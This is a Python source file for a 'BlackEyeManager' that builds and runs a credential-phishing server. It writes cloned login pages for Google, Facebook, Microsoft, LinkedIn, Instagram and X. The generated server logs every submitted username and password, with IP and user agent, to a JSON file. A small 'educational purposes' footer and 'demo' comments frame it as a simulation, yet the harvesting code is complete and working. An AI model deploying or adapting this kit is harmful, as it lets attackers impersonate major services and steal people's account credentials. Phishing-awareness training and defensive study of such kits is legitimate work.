import os
import subprocess
import time
import requests
import json
import signal
import psutil
from pathlib import Path

class BlackEyeManager:
    def __init__(self):
        self.blackeye_path = "/tmp/blackeye"
        self.server_process = None
        self.server_port = 8080
        self.is_running = False
        
    def install_blackeye(self):
        """Download and install BlackEye if not present"""
        try:
            if os.path.exists(self.blackeye_path):
                return True
                
            # Create BlackEye directory
            os.makedirs(self.blackeye_path, exist_ok=True)
            
            # Download BlackEye (simulate installation for demo)
            self._create_mock_blackeye()
            
            return True
            
        except Exception as e:
            print(f"Error installing BlackEye: {e}")
            return False
    
    def _create_mock_blackeye(self):
        """Create mock BlackEye templates for demonstration"""
        templates_dir = os.path.join(self.blackeye_path, "templates")
        os.makedirs(templates_dir, exist_ok=True)
        
        # Create mock template files
        templates = {
            "google": self._google_template(),
            "facebook": self._facebook_template(),
            "microsoft": self._microsoft_template(),
            "linkedin": self._linkedin_template(),
            "instagram": self._instagram_template(),
            "twitter": self._twitter_template()
        }
        
        for template_name, template_content in templates.items():
            template_dir = os.path.join(templates_dir, template_name)
            os.makedirs(template_dir, exist_ok=True)
            
            with open(os.path.join(template_dir, "index.html"), "w") as f:
                f.write(template_content)
                
        # Create main server script
        server_script = """
import http.server
import socketserver
import os
import urllib.parse
import json
from datetime import datetime

class PhishingHandler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/':
            self.path = '/templates/google/index.html'
        super().do_GET()
    
    def do_POST(self):
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        
        # Parse form data
        data = urllib.parse.parse_qs(post_data.decode('utf-8'))
        
        # Save captured credentials
        captured = {
            'timestamp': datetime.now().isoformat(),
            'ip': self.client_address[0],
            'data': data,
            'user_agent': self.headers.get('User-Agent', '')
        }
        
        # Save to file
        os.makedirs('/app/data', exist_ok=True)
        with open('/app/data/captured_credentials.json', 'a') as f:
            f.write(json.dumps(captured) + '\\n')
        
        # Redirect to educational page
        self.send_response(302)
        self.send_header('Location', '/educational')
        self.end_headers()

if __name__ == "__main__":
    PORT = 8080
    os.chdir('/tmp/blackeye')
    with socketserver.TCPServer(("", PORT), PhishingHandler) as httpd:
        print(f"BlackEye server running on port {PORT}")
        httpd.serve_forever()
"""
        
        with open(os.path.join(self.blackeye_path, "server.py"), "w") as f:
            f.write(server_script)
    
    def _google_template(self):
        """Google login template"""
        return '''
<!DOCTYPE html>
<html>
<head>
    <title>Sign in - Google Accounts</title>
    <style>
        body { font-family: Arial, sans-serif; background: #f5f5f5; }
        .container { max-width: 400px; margin: 100px auto; background: white; padding: 40px; border-radius: 8px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
        .logo { text-align: center; margin-bottom: 30px; }
        .form-group { margin-bottom: 20px; }
        input { width: 100%; padding: 12px; border: 1px solid #ddd; border-radius: 4px; }
        button { width: 100%; padding: 12px; background: #4285f4; color: white; border: none; border-radius: 4px; cursor: pointer; }
        .google-logo { color: #4285f4; font-size: 24px; font-weight: bold; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <div class="google-logo">Google</div>
        </div>
        <h2>Sign in</h2>
        <p>Use your Google Account</p>
        <form method="post" action="/">
            <div class="form-group">
                <input type="email" name="email" placeholder="Email or phone" required>
            </div>
            <div class="form-group">
                <input type="password" name="password" placeholder="Password" required>
            </div>
            <button type="submit">Sign In</button>
        </form>
        <p style="margin-top: 20px; font-size: 12px; color: #666; text-align: center;">
            This is a simulated phishing page for educational purposes
        </p>
    </div>
</body>
</html>
'''
    
    def _facebook_template(self):
        """Facebook login template"""
        return '''
<!DOCTYPE html>
<html>
<head>
    <title>Facebook - Log In or Sign Up</title>
    <style>
        body { font-family: Helvetica, Arial, sans-serif; background: #f0f2f5; }
        .container { max-width: 400px; margin: 100px auto; background: white; padding: 40px; border-radius: 8px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); }
        .logo { text-align: center; margin-bottom: 30px; color: #1877f2; font-size: 36px; font-weight: bold; }
        .form-group { margin-bottom: 15px; }
        input { width: 100%; padding: 14px; border: 1px solid #dddfe2; border-radius: 6px; font-size: 16px; }
        button { width: 100%; padding: 14px; background: #1877f2; color: white; border: none; border-radius: 6px; font-size: 16px; font-weight: bold; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">facebook</div>
        <form method="post" action="/">
            <div class="form-group">
                <input type="text" name="email" placeholder="Email or Phone Number" required>
            </div>
            <div class="form-group">
                <input type="password" name="password" placeholder="Password" required>
            </div>
            <button type="submit">Log In</button>
        </form>
        <p style="margin-top: 20px; font-size: 12px; color: #666; text-align: center;">
            This is a simulated phishing page for educational purposes
        </p>
    </div>
</body>
</html>
'''
    
    def _microsoft_template(self):
        """Microsoft 365 login template"""
        return '''
<!DOCTYPE html>
<html>
<head>
    <title>Sign in to your Microsoft account</title>
    <style>
        body { font-family: "Segoe UI", Tahoma, Arial, sans-serif; background: #f3f2f1; }
        .container { max-width: 440px; margin: 100px auto; background: white; padding: 40px; border-radius: 2px; box-shadow: 0 2px 6px rgba(0,0,0,0.1); }
        .logo { text-align: left; margin-bottom: 30px; }
        .ms-logo { color: #0078d4; font-size: 24px; font-weight: 600; }
        .form-group { margin-bottom: 20px; }
        input { width: 100%; padding: 12px; border: 1px solid #605e5c; border-radius: 2px; }
        button { width: 100%; padding: 12px; background: #0078d4; color: white; border: none; border-radius: 2px; cursor: pointer; }
        h2 { font-weight: 600; color: #323130; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <div class="ms-logo">Microsoft</div>
        </div>
        <h2>Sign in</h2>
        <form method="post" action="/">
            <div class="form-group">
                <input type="email" name="email" placeholder="Email, phone, or Skype" required>
            </div>
            <div class="form-group">
                <input type="password" name="password" placeholder="Password" required>
            </div>
            <button type="submit">Sign in</button>
        </form>
        <p style="margin-top: 20px; font-size: 12px; color: #666; text-align: center;">
            This is a simulated phishing page for educational purposes
        </p>
    </div>
</body>
</html>
'''
    
    def _linkedin_template(self):
        """LinkedIn login template"""
        return '''
<!DOCTYPE html>
<html>
<head>
    <title>LinkedIn: Log In or Sign Up</title>
    <style>
        body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto; background: #f3f2ef; }
        .container { max-width: 400px; margin: 100px auto; background: white; padding: 40px; border-radius: 8px; box-shadow: 0 0 0 1px rgba(0,0,0,0.15); }
        .logo { text-align: center; margin-bottom: 30px; color: #0a66c2; font-size: 28px; font-weight: bold; }
        .form-group { margin-bottom: 15px; }
        input { width: 100%; padding: 12px; border: 1px solid rgba(0,0,0,0.15); border-radius: 4px; }
        button { width: 100%; padding: 16px; background: #0a66c2; color: white; border: none; border-radius: 24px; font-weight: 600; cursor: pointer; }
        h1 { text-align: center; color: rgba(0,0,0,0.9); font-weight: 400; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">Linked<span style="background: #0a66c2; color: white; padding: 2px 4px; border-radius: 2px;">in</span></div>
        <h1>Sign in</h1>
        <form method="post" action="/">
            <div class="form-group">
                <input type="email" name="email" placeholder="Email or Phone" required>
            </div>
            <div class="form-group">
                <input type="password" name="password" placeholder="Password" required>
            </div>
            <button type="submit">Sign in</button>
        </form>
        <p style="margin-top: 20px; font-size: 12px; color: #666; text-align: center;">
            This is a simulated phishing page for educational purposes
        </p>
    </div>
</body>
</html>
'''
    
    def _instagram_template(self):
        """Instagram login template"""
        return '''
<!DOCTYPE html>
<html>
<head>
    <title>Instagram</title>
    <style>
        body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto; background: #fafafa; }
        .container { max-width: 350px; margin: 100px auto; background: white; padding: 40px; border: 1px solid #dbdbdb; }
        .logo { text-align: center; margin-bottom: 30px; font-family: "Billabong", cursive; font-size: 36px; }
        .form-group { margin-bottom: 10px; }
        input { width: 100%; padding: 10px; border: 1px solid #dbdbdb; border-radius: 3px; background: #fafafa; }
        button { width: 100%; padding: 8px; background: #0095f6; color: white; border: none; border-radius: 4px; font-weight: 600; cursor: pointer; margin-top: 10px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">Instagram</div>
        <form method="post" action="/">
            <div class="form-group">
                <input type="text" name="username" placeholder="Phone number, username, or email" required>
            </div>
            <div class="form-group">
                <input type="password" name="password" placeholder="Password" required>
            </div>
            <button type="submit">Log In</button>
        </form>
        <p style="margin-top: 20px; font-size: 12px; color: #666; text-align: center;">
            This is a simulated phishing page for educational purposes
        </p>
    </div>
</body>
</html>
'''
    
    def _twitter_template(self):
        """Twitter/X login template"""
        return '''
<!DOCTYPE html>
<html>
<head>
    <title>X (formerly Twitter)</title>
    <style>
        body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto; background: #000; color: #fff; }
        .container { max-width: 400px; margin: 100px auto; background: #000; padding: 40px; border-radius: 16px; }
        .logo { text-align: center; margin-bottom: 30px; font-size: 36px; font-weight: bold; }
        .form-group { margin-bottom: 20px; }
        input { width: 100%; padding: 12px; border: 1px solid #333; border-radius: 4px; background: #000; color: #fff; }
        button { width: 100%; padding: 12px; background: #1d9bf0; color: white; border: none; border-radius: 20px; font-weight: bold; cursor: pointer; }
        h1 { text-align: center; font-weight: bold; margin-bottom: 30px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">𝕏</div>
        <h1>Sign in to X</h1>
        <form method="post" action="/">
            <div class="form-group">
                <input type="text" name="username" placeholder="Phone, email, or username" required>
            </div>
            <div class="form-group">
                <input type="password" name="password" placeholder="Password" required>
            </div>
            <button type="submit">Sign in</button>
        </form>
        <p style="margin-top: 20px; font-size: 12px; color: #666; text-align: center;">
            This is a simulated phishing page for educational purposes
        </p>
    </div>
</body>
</html>
'''
    
    def start_server(self, template="google"):
        """Start BlackEye server with specified template"""
        try:
            if self.is_running:
                self.stop_server()
            
            if not self.install_blackeye():
                return False
            
            # Start the server
            cmd = ["python", "server.py"]
            self.server_process = subprocess.Popen(
                cmd,
                cwd=self.blackeye_path,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                preexec_fn=os.setsid
            )
            
            # Wait for server to start
            time.sleep(2)
            
            # Check if server is running
            if self._is_server_responsive():
                self.is_running = True
                return True
            else:
                return False
                
        except Exception as e:
            print(f"Error starting BlackEye server: {e}")
            return False
    
    def stop_server(self):
        """Stop BlackEye server"""
        try:
            if self.server_process:
                os.killpg(os.getpgid(self.server_process.pid), signal.SIGTERM)
                self.server_process = None
                self.is_running = False
                return True
        except Exception as e:
            print(f"Error stopping BlackEye server: {e}")
            return False
    
    def _is_server_responsive(self):
        """Check if server is responding"""
        try:
            response = requests.get(f"http://localhost:{self.server_port}", timeout=5)
            return response.status_code == 200
        except:
            return False
    
    def get_server_status(self):
        """Get current server status"""
        return {
            "is_running": self.is_running,
            "port": self.server_port,
            "url": f"http://localhost:{self.server_port}" if self.is_running else None
        }